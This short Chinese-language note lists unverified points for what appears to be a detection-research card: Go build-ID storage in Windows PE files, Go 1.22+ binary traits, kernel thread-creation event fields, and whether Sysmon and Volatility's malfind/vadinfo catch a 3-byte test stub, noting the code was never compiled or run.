未核实项：`go1.xx` 各版本在 Windows PE 中存放构建 ID 的具体节/资源形式与清空后的读取表现；Go 1.22+ 在 `CGO_ENABLED=0` 下的准确体积区间、节区清单与导入函数集合；`Microsoft-Windows-Kernel-Process` 线程创建事件的精确事件号与字段；Sysmon 1/3/7/25 与 `malfind`/`vadinfo` 对本卡 3 字节测试桩的实际命中情况；本卡源码未交叉编译、未运行，证据状态为「文档核对」，相关检测规则映射写卡时回填。
